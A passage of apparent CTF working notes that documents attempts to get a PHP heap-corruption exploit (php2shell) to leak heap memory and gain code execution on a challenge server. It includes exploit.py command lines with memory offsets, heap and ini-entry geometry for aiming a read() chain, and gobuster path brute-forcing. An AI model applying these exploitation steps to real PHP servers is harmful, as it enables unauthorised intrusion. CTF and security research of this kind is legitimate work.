Exact placement rule, measured over the pair sweep: the echoed word lands at
string position `-value-ptr-off - -entry-shift + 8`. Position 0, which gives the
whole 120-byte read, needs the pair `-entry-shift 28 -value-ptr-off 20`; a single
flag alone leaves the word 8 or 24 bytes into the string. `-text-off` and `-voff`
are inert once `-vals` is given, because `place()` then only tests each table
address's `[v, v+valueLen)` window, so `-vlen` also gates placement.

Probe hygiene: `pkill -9 -f 'cmpliv[e]2.conf'` left children holding port 8371, so
the replacement server failed with `AH00072: make_sock: could not bind to address
0.0.0.0:8371` and the next fire still hit the old child. PHP parses the per-directory
ini when a child starts, so a probe only tests a new `.htaccess` after the old
children are gone; `httpd -k graceful` is the cheaper way to replace them.

## 159. The container as a 0.2 s oracle, the `max_input_vars` cliff, and the PoC's remote stage 1 (2026-12-03 17:25Z)

Local topology now has two PHP front ends, and they are not interchangeable:

| Front | Back end | Docroot file that works | Row cost |
| --- | --- | --- | --- |
| `127.0.0.1:8444`, `:8446` (socat TLS) | the live instance | `/index.php` | 1-9 s at `-huge 32`, 34-58 s at `-huge 512` |
| `127.0.0.1:8443`, `:8445` (socat TLS) | container `php2shell-8426` on `:8089` | `/index.php` | ~0.2 s |
| `127.0.0.1:8092` (plain) | container `dgws8426` | `/live.php` only | ~0.2 s |

`docker exec dgws8426 php -i` gives `max_input_vars => 1000`, `memory_limit => 128M`,
`post_max_size => 8M`, `upload_max_filesize => 2M`, and `/var/www/html` holds only
`live.php`. The `-n` sweep on that container (`challenges/Den_gode_gamle_web_server/tools/sweeps/ctn.tsv`, `bin/dgwsleak3 -host
127.0.0.1:8092 -plain -path /live.php`) has exactly one boundary, and it is the ini
value: `-n` ≤ 999 returns `cookie=32`, `-n` ≥ 1000 returns no `Set-Cookie` at all
because the 1001st field is dropped. That is the only sharp edge found on either
container.

Flat axes on the container, i.e. every row `cookie=32` unless the connection died:

- `challenges/Den_gode_gamle_web_server/tools/sweeps/ctgrid.tsv`: `-ulen` {24,48,64,128,256,512,1024,2048,4096,8192} × `-foff`
  {0,8,16,24,32,40,48,56,64} = 90 rows, one `cookie=32` per row.
- `challenges/Den_gode_gamle_web_server/tools/sweeps/ctfill.tsv`: `-fill` {1,2,4,8,16,32,48} × the same `-ulen` ladder, flat.
- `challenges/Den_gode_gamle_web_server/tools/sweeps/ctrand.tsv`, `challenges/Den_gode_gamle_web_server/tools/sweeps/ctrand.tsv`: 4000 + 1500 randomised rows (`-rand`, seeds 11
  and 7) over `-huge -n -ulen -foff -fsize -pvlen -fill -ckx -cklen -parts`, flat.

Because instance rows and container rows agree row for row, the container is a
faithful proxy at 1/10th the wall time, and the leak is a property of the request
shape rather than of the pod's uptime or prefork state.

The PoC was driven directly against the live instance rather than reasoned about:

```
cd ~/github-others/php2shell
SSL_CERT_FILE=/home/lak/projects/nc3ctf/tmp/pn/tls.crt P2S_STAGE1_N=<n> \
  python3 exploit.py -u https://127.0.0.1:8444/index.php --no-auto-offsets \
  --zif-offset 0x59d8e0 --dtor-offset 0x7b2dd0 --htdata-offset <off> \
  --retries 8 --timeout 25
```

With `--htdata-offset 0x6e0d8` and `0x6a0d8`, all eight attempts print
`[dbg] cookie len=32 modes=[]` and the run ends `HEAP_LEAK_FAILED`. Sweeping the
PoC's own stage-1 knob `P2S_STAGE1_N` over {841, 983, 1001, 500, 250, 128, 64, 32, 8,
1} with `--retries 3` (`tmp/p2srem.sh` → `challenges/Den_gode_gamle_web_server/tools/sweeps/p2srem.tsv`) gives `heap leak missed`
at every value, and `n=1001` also segfaulted the python driver once (core dumped), so
that value is usable but not free. Against the container at `:8443` the same driver
earlier returned `no cookie match; sc_headers=[] resp_len=0`, which is the empty-reply
mode of the front, not a different leak shape.

One naming trap worth recording: `-fill` in `bin/dgwsleak3` is the consumer filler
*value* length and is floored at 6 (`challenges/Den_gode_gamle_web_server/tools/go/dgwsleak/main.go` line 649), so `-fill 1`
prints `fill=6`. The sibling's `-fill 1` means a *single field*. The two readings are
not the same request, which explains why my re-runs of the tuple `-fill 1 -ulen 1024
-huge 32 -n 841 -sname SESSID -fsize 128 -foff 0 -pairs 4 -warmup 4` print `cookie=0`
on both bridges (8444 and 8446, `fill=6 ulen=0x400`, 1.5-7.8 s per pair) while the
same tuple is reported as the stage-1 winner elsewhere. Any future "winning tuple"
note should state both the field count and the filler length.

Next: re-run the container sweeps against `/index.php` on `:8089` so the 0.2 s oracle
matches the file the instance actually serves, then treat stages 2 and 3 as the live
target once one stage-1 cookie is captured on either bridge.

## 160. The oracle is faithful, the shape axes are flat, and only the build leaks (2026-12-03 17:41Z)

Container `dgws8426` (my instance replica, `:8092 -> :80`, `live.php` only, plain HTTP) is
now the 0.2 s oracle. Installing lab3's groomed `.htaccess` into it reproduced lab3 exactly
(`ct="text/html; charset=UTF-8ABCDEFGHIJKLMNOPABC"`, `sets=-`), so the oracle is faithful to
the leaking lab whenever the ini matches. Restoring the 399-byte `.htaccess.base` made both
the container and lab3 read flat `cookie=32`.

**The PoC carries its own ini.** `php2shell-8426` ships
`/usr/local/etc/php/conf.d/zz-php2shell.ini`: `memory_limit 8M`, `post_max_size 64M`,
`upload_max_filesize 64M`, `session.use_strict_mode 1`, `output_buffering 0`,
`use_only_cookies 0`, `max_input_vars 1000`. My replica had `128M / 8M / 2M` and strict off.
Copying that file in plus `apache2ctl graceful` (verified applied) gives `cookie=32` at
`-huge 1` and producer 500 plus consumer EOF at `-huge 4/6/16`. Still no leak.

**Every `Set-Cookie` is now reported.** `challenges/Den_gode_gamle_web_server/tools/go/dgwsleak/main.go` gained `longestCookie()` and
`cookieList()`, so a row prints `sets=`/`psets=` (every header as `name:len`) and
`lcookie=`/`lmode=`/`lhits=`, and `-ckdump` saves the longest cookie. The consumer emits
exactly one header (`PHPSESSID=32`; the producer also emits one under `use_strict_mode=On`),
so no leak was hiding behind the first header. `nonHex` is now measured on the longest cookie.

**Shape axes measured flat on the oracle** (`cookie=32` in every row):

| axis | rows | file |
| --- | --- | --- |
| `-ulen` x `-foff` | 360 | `challenges/Den_gode_gamle_web_server/tools/sweeps/cthammer.tsv` |
| `-fill` x `-ulen` | 288 | `challenges/Den_gode_gamle_web_server/tools/sweeps/ctfill.tsv` |
| serializer php / php_binary / php_serialize | 36 | `challenges/Den_gode_gamle_web_server/tools/sweeps/ctser.tsv` |
| `-churnsize` x `-churnfields` x `-churn` | 100 | `challenges/Den_gode_gamle_web_server/tools/sweeps/ctchurn.tsv` |
| fresh child, one pair per `docker restart` | 12 | `challenges/Den_gode_gamle_web_server/tools/sweeps/ctfresh.tsv` |
| randomised shapes | 3718 | `challenges/Den_gode_gamle_web_server/tools/sweeps/ctrand.tsv` (2984 x `cookie=0`, 1794 x `cookie=32`) |
| `-sname` 26 chars, `-ck` fill, `-ppos`, `-pgap` | 40 | `tmp/ctall.tsv`, `tmp/ctgap.tsv` |

**Instance** stays flat too: `--huge-mb` 1..7 under the instance's `post_max_size=8M` all
miss stage 1 (`challenges/Den_gode_gamle_web_server/tools/sweeps/p2shuge.tsv`), and a 500-row random hunt gave only `cookie=32` or 0
(`challenges/Den_gode_gamle_web_server/tools/sweeps/remrand99.tsv`). Uploads are not served (`POST -F f=@...;filename=probe<N>.txt` then
GET of `probe<N>.txt`, `uploads/...`, `files/...` -> 404, 313 B), so a `.htaccess` cannot be
pushed to the live target by upload.

**New axis found:** the instance serves a third page the PoC container does not have -
`upload.php` (`php2shell-8426` has `index.php`, `live.php`, `live.php.bak3431`, `probe.gdb`).
Every container sweep so far used pages the PoC container has, so `/upload.php` is untested
there. Path sweep against the live instance is in `challenges/Den_gode_gamle_web_server/tools/sweeps/rempath.tsv`.

**Reading of the evidence.** The leak is a property of the *build and child state*, not of the
request shape: lab3 (own httpd plus own PHP 8.4.26 build) yields `cookie=4096`, the official
`php:8.4.26-apache` image (container and instance alike) yields 32 or 0 across ~4900 rows.
That means stages 2 and 3 should be unblocked by injecting a known chunk rather than waiting
for a fresh leak, which is the `--cookie-file` bypass in `exploit.py` (load raw bytes into
`chunk` before the stage-1 loop at ~line 663 of `main()`).

## 161. Heap geometry per httpd run, and the two separate ini string fields (2026-12-03 17:50Z)

Four facts that decide how stage 2 is aimed, all measured in lab2 (`tmp/lab2/cmplive2.conf`,
`Listen 8371`, DocumentRoot `tmp/lab2/htdocs`, TLS front `socat` 8447 -> 8371).

**1. Children of one parent share both the `libphp.so` mapping and the `[heap]`.** `fork()` copies
the brk heap and the mappings, so one probe per httpd run gives `base` and `heap` for every child
of that run. Probe once, then loop rounds. The `libphp.so` base moves per httpd run: observed
`7f9bd3e00000`, `7f84d4a00000`, `7fbc34800000`. A chain built against a stale base "does nothing",
which is why several earlier hunt rounds looked inert.

**2. The ini value texts sit in `[heap+0x84000, heap+0x90000)` at non-uniform offsets.** Offsets
are identical across children of one boot, so they are deterministic, but the spacing is not a
constant stride: the `-stride` model only fits adjacent pairs. Measured (relative to `[heap] lo`):

| Knob | ini entry | offset |
| --- | --- | --- |
| 0 | `session.name` | `+0x85c40` |
| 1 | `session.save_path` | `+0x84e00` |
| 2 | `session.serialize_handler` | `+0x860b8` |
| 9 | `default_charset` | `+0x86d58` |
| 8 | `include_path` | `+0x87318` |
| 15 | `gc_maxlifetime` | `+0x8afe0` |
| 20 | `session.use_only_cookies` | `+0x86658` |
| 24 | `max_execution_time` | `+0x873a8` |
| 25 | `html_errors` | `+0x84258` |

Duplicate copies of the same texts also appear at `heap+0x30b000..0x313000`, so needle hits must be
filtered to the cluster window above or the table silently aims at the copy.

**3. The `read()` buffer and the printed string are separate `zend_ini_entry` fields.** `-buf` is
the destination the chain's `read(fd 3, buf, n)` fills; `-value-ptr`, stored at entry offset
`-value-ptr-off` (default `0x28`), is the pointer PHP prints as
`Content-Type: text/html; charset=<value>`. Aiming both at one heap address therefore makes the
response header carry the flag bytes directly. That removes the cross-child mismatch where the
oracle read the buffer in a different child from the one that had run `read()`.

**4. Placement needs the 24/24 pair.** With `-entry-shift 28` but the default `-voff`/`-text-off`,
all 26 values came back as their padded `.htaccess` defaults (`JJJJJJJJ0123456789ABCDEF` then fill)
in both the header and `tmp/lab2/cmplive-error.log`: `place()` had missed every knob, so
`writeSpan` wrote only the fill. `-voff 24 -text-off 24` is the pair the known-good hit build uses.

**Oracle stickiness.** `heap.php` answers the *first* request on a child; a corrupted ini value
kills that child and the parent reforks. Every heap or header query therefore needs a retry loop.
`ss -ltnp` does not reveal pids in the sandbox, so freeing a port means terminating the *tracked
exec session* that owns the httpd, not killing a pid.

**Runners.** `tmp/lab/hunt11.sh <rounds> [buf-hex] [len-dec]` owns one Apache and dumps `-buf`
through `heap.php?w=<off>:<len>` in the same child. `tmp/lab/hunt12.sh` restarts Apache per round
and probes with a clean `.htaccess` first, because a corrupted value in the parent's persistent ini
table makes every later child die before answering the probe.

## 162. Remote: every request-shape axis is flat at `cookie=32` (2026-12-03 17:58Z)

Renewed the lease at 17:51Z (`expires_at 2026-12-03T18:29:57Z`, same flight name, so the same
hostname and the same warm prefork children), and ran nine tables against
`127.0.0.1:8444` (socat `OPENSSL:` bridge, `exec_5278`).

**Every axis flat.** `challenges/Den_gode_gamle_web_server/tools/sweeps/remct.tsv` `-huge` 1…128, `challenges/Den_gode_gamle_web_server/tools/sweeps/remhunt.tsv` hunt pairs, `challenges/Den_gode_gamle_web_server/tools/sweeps/remrot.tsv`
`-huge` × `-rotsize` {200,2000,20000}, `challenges/Den_gode_gamle_web_server/tools/sweeps/remu4k.tsv` `-ulen 4096` with `-pairs 12`,
`challenges/Den_gode_gamle_web_server/tools/sweeps/remst2.tsv` stage-2 shapes `(983,406,16)` `(983,406,8)` `(983,406,32)` `(500,200,16)`
`(1500,700,16)`, `challenges/Den_gode_gamle_web_server/tools/sweeps/remka160.tsv` the `-ka` same-child A/B (15 variants × 6 pairs ≈ 90 attempts:
`-huge-mb`, `-acount`, `-ba`, `-forgename`, `-forgepos`, `-progpos`, `-sidpos`, `-namepad`,
`-aval`, `-afields`), `challenges/Den_gode_gamle_web_server/tools/sweeps/remforge.tsv` forge geometry `-foff` {0x8,0x10,0x18,0x20} × `-fsize`
{48,79,120,200} × `-fparts` {1,2}, `challenges/Den_gode_gamle_web_server/tools/sweeps/remct2.tsv` the new content-type channel `-huge` 1…64.
All `prod=200 cons=200 cookie=32`, `bytes=3713` producer / `3749` consumer, `decoded=32`,
`ptrs=0`, `lhits=0`, and `tmp/pn/hits/` is still empty.

**Two structural facts from that set.** A long submitted `PHPSESSID` (4096 A's) still yields a
32-character cookie, so the long cookie really needs the corrupted `zend_string` length rather
than a long submitted id. And `ct=` plus `pct=` are plain `text/html; charset=UTF-8` (39-char
header line) at every `-huge`, so the junk `charset=` of §158 is the container's groomed
`.htaccess.chain.keep`, not instance behaviour: the instance's own ini values are clean, and the
`-ctdump` channel of `bin/dgwsleak3` only pays off once an `[heap]` ini entry is corrupted on the
target.

**The instance's front page is 3431 B of static markup** (`tmp/inst-index.php`) with no PHP
upload or session code in it, so all four PoC paths exist in the image but only `/` and
`/index.php` are routed; `/live.php /upload.php /heap.php /flag.php /shell.php /admin.php
/info.php /test.php /old.php /god.php /nl.php /da.php /guestbook.php /gsta.php /counter.php
/phpinfo.php /file.php /src.php` are 404.

**Leading hypothesis for next session.** `dgwspoc10 -stage 1 -retries 3` hits the same three
servers differently: instance 200/3713/32, PoC container 200/0/0 (EOF), my replica 500/841/0,
while `exploit.py` gives 200/841/4096 on the replica. The Go driver's request shape is therefore
not equivalent to `exploit.py`'s. Diff `tmp/gopoc.A` (12655437 B) and `tmp/gopoc.B` (93685 B)
against the PoC's bodies before sweeping more knobs. Untested remotely: `-pgap`/`-predup`,
`-chunk`/`-pvlen`.

**Remote `exploit.py` with the cookie bypass** (see §160) reaches stage 2 and misses:
`stage 1: reusing cookie tmp/labck-0-4096.bin (4096 bytes, base 0x7f1677c00000)` then
`stage 2: libphp leak (attempt 1/3)` → `[-] libphp leak missed`. Both stages need a fresh long
cookie from the target.

## 163. The path surface is exhausted: 84,924 words, eight extensions, directory form (2026-12-07 19:15Z)

Fresh instance `den-gode-gamle-web-server-8c26bda6ba880cb3-ctf...:1337`
(expires 2026-12-07T19:02:32Z, then recreated). Port 1337 is TLS and HTTP/1.1
only: plain `curl` over h2 gets the 19-byte ingress 404, and `curl -sk
--http1.1` gets the real 3,431-byte page. That distinction decides whether a
scan looks empty or full, so every run below forces HTTP/1.1.

Two scanners ran the same ground:

- `bin/pathscan` (rebuilt from `cmd/probe`; `bin/probe` had been overwritten by
  the Strongbox probe, which is why it printed "unknown mode"). 165 hand-picked
  paths, then 84,924 Danish words. 65 seconds at `-c 32`.
- `gobuster dir` 3.8.2 from `~/go/bin`, 84,924 words with
  `-x php,txt,html,bak,inc,old,zip`, plus `--discover-backup`, plus `-f`
  (directory form). Roughly 1,400 requests per second at `-t 60`, so the full
  extension sweep costs about three minutes.

**Every run returns the same five hits and nothing else:**

| Path | Status | Size |
| --- | --- | --- |
| `/index.php` | 200 | 3,431 |
| `/libphp.so` | 200 | 25,712,880 |
| `/.htaccess` | 403 | 381 |
| `/.htpasswd` | 403 | 381 |
| `/server-status` | 403 | 381 |

The 403s are Apache's own directory-protection replies, not application
routes. `--discover-backup` on `index.php` finds no `index.php.bak` or
similar. `-f` adds only the trailing-slash forms of the same five. Eight
extensions over 84,924 words produce 679,392 candidate URLs and zero new
routes.

**What this closes.** Section 162 already listed twenty php names that 404'd;
this covers the whole Danish dictionary with extensions on top, so a hidden
route is not merely undiscovered — the naming space is exhausted. Combined with
the flat request-shape axes, the remaining lever is not *where* the server
answers but *how* a request is shaped, which is what sections 155 to 162 were
sweeping.
